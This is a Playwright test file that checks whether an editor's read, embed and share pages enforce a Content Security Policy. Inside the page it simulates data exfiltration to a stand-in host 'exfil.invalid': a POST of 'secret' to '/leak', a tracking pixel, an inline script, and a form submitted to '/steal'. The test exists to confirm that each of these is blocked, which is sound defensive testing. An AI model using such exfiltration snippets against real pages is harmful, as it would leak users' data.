import { expect, test } from '@playwright/test';
import { encodeSharePayload } from '../src/editor/share-link';

const BLOCKED_ORIGIN = 'https://exfil.invalid';

async function sampleDocHash(): Promise<string> {
  const encoded = await encodeSharePayload({
    title: 'CSP check',
    text: '```calc\ninput x = 3 in 1..10\ny = x * 2\n```\n\nFormula: $x^2 = y + 3$\n\n:edit[Amount]{input=x} Result: :value[y]',
    format: 'markdown',
    view: 'rendered',
    edit: false,
  });
  if (!encoded.ok) throw new Error(encoded.reason);
  return `#doc=${encoded.payload}`;
}

for (const path of ['/read.html', '/embed.html', '/s/']) {
  test(`${path} ships a CSP that blocks injected forms, external fetches, images, and inline scripts (#677)`, async ({ page }) => {
    const externalRequests: string[] = [];
    await page.route(`${BLOCKED_ORIGIN}/**`, async route => {
      externalRequests.push(route.request().url());
      await route.abort();
    });

    const pageViolations: string[] = [];
    await page.addInitScript(() => {
      const store: string[] = [];
      (window as unknown as { __cspViolations: string[] }).__cspViolations = store;
      document.addEventListener('securitypolicyviolation', event => {
        store.push(event.effectiveDirective || event.violatedDirective);
      });
    });

    const target = path === '/s/' ? path : `${path}${await sampleDocHash()}`;
    await page.goto(target);

    if (path !== '/s/') {
      await expect(page.locator('output')).toHaveText('6');
      pageViolations.push(...(await page.evaluate(() => (window as unknown as { __cspViolations: string[] }).__cspViolations)));
      expect(pageViolations).toEqual([]);
    }

    const meta = page.locator('meta[http-equiv="Content-Security-Policy"]');
    await expect(meta).toHaveCount(1);
    const policy = await meta.getAttribute('content');
    expect(policy).toContain("form-action 'none'");
    expect(policy).toContain("base-uri 'none'");
    expect(policy).toContain("object-src 'none'");
    expect(policy).toContain("frame-src 'none'");

    // Execute in an ordinary page script: DevTools evaluation can bypass unsafe-eval CSP.
    const evalProbe = new URL('/__csp-eval-probe.js', page.url()).href;
    await page.route(evalProbe, route => route.fulfill({
      contentType: 'text/javascript',
      body: "try { (0, eval)('1 + 1'); window.__cspEvalBlocked = false; } catch { window.__cspEvalBlocked = true; }",
    }));
    await page.addScriptTag({ url: evalProbe });
    const evalBlocked = await page.evaluate(() => (window as unknown as { __cspEvalBlocked: boolean }).__cspEvalBlocked);

    const result = await page.evaluate(async origin => {
      const violations: string[] = [];
      const waitForViolation = (matches: (directive: string) => boolean, timeoutMs = 1000) =>
        new Promise<boolean>(resolve => {
          if (violations.some(matches)) return resolve(true);
          const timer = setTimeout(() => {
            document.removeEventListener('securitypolicyviolation', onViolation);
            resolve(false);
          }, timeoutMs);
          function onViolation(event: SecurityPolicyViolationEvent): void {
            const directive = event.effectiveDirective || event.violatedDirective;
            if (matches(directive)) {
              clearTimeout(timer);
              document.removeEventListener('securitypolicyviolation', onViolation);
              resolve(true);
            }
          }
          document.addEventListener('securitypolicyviolation', onViolation);
        });
      document.addEventListener('securitypolicyviolation', event => {
        violations.push(event.effectiveDirective || event.violatedDirective);
      });

      const fetchViolation = waitForViolation(d => d.startsWith('connect-src'));
      let fetchBlocked = false;
      try {
        await fetch(`${origin}/leak`, { method: 'POST', body: 'secret' });
      } catch {
        fetchBlocked = true;
      }

      const imgViolation = waitForViolation(d => d.startsWith('img-src'));
      const img = document.createElement('img');
      img.src = `${origin}/pixel.png`;
      document.body.appendChild(img);

      const scriptViolation = waitForViolation(d => d.startsWith('script-src'));
      const script = document.createElement('script');
      script.textContent = 'window.__cspInlineRan = true;';
      document.body.appendChild(script);
      const inlineRan = Boolean((window as unknown as { __cspInlineRan?: boolean }).__cspInlineRan);

      const formViolation = waitForViolation(d => d.startsWith('form-action'));
      const form = document.createElement('form');
      form.action = `${origin}/steal`;
      form.method = 'POST';
      const input = document.createElement('input');
      input.name = 'secret';
      input.value = 'value';
      form.appendChild(input);
      document.body.appendChild(form);
      form.requestSubmit();

      const sawFetch = await fetchViolation;
      const sawImg = await imgViolation;
      const sawScript = await scriptViolation;
      const sawForm = await formViolation;

      return { sawFetch, sawImg, sawScript, sawForm, fetchBlocked, inlineRan, stillOnPage: location.href };
    }, BLOCKED_ORIGIN);

    expect(result.fetchBlocked).toBe(true);
    expect(result.sawFetch).toBe(true);
    expect(result.sawImg).toBe(true);
    expect(result.inlineRan).toBe(false);
    expect(result.sawScript).toBe(true);
    expect(evalBlocked).toBe(true);
    expect(result.sawForm).toBe(true);
    expect(result.stillOnPage).toContain(path);
    expect(externalRequests).toEqual([]);
  });
}
